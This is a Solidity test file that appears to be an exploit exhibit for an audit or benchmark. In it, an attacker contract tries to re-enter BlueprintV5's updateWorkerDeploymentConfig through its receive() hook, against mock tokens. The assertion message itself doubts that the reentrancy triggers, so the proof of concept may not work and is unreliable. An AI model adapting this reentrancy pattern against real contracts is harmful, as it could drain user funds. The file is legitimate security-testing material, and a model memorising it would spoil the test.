// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../src/BlueprintV5.sol";

contract ReenterAttacker_9114_L08_r2 {
    BlueprintV5 public bp;
    MockERC20 public tok;
    bytes32 public pid;
    bytes32 public rid;
    uint256 public reenters;
    bool public attacking;

    constructor(BlueprintV5 _bp, MockERC20 _tok) {
        bp = _bp;
        tok = _tok;
    }

    function setIds(bytes32 _pid, bytes32 _rid) external {
        pid = _pid;
        rid = _rid;
    }

    function go() external {
        attacking = true;
        bp.updateWorkerDeploymentConfig(address(tok), pid, rid, "config1");
        attacking = false;
    }

    receive() external payable {
        if (attacking && reenters < 3) {
            reenters++;
            bp.updateWorkerDeploymentConfig(address(tok), pid, rid, "reentrant");
        }
    }
}

contract Exploit_9114_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        ReenterAttacker_9114_L08_r2 atk = new ReenterAttacker_9114_L08_r2(blueprint, mockToken);
        _attacker(address(atk));
        _protocol(address(blueprint));

        mockToken.mint(address(atk), 1000e18);
        vm.deal(address(atk), 10 ether);

        vm.prank(address(atk));
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("atk-project");
        vm.prank(address(atk));
        bytes32 rid = blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, rid);

        atk.setIds(pid, rid);
        atk.go();

        assertGt(atk.reenters(), 0, "reentrancy did not occur - no refund mechanism exists");
    }
}

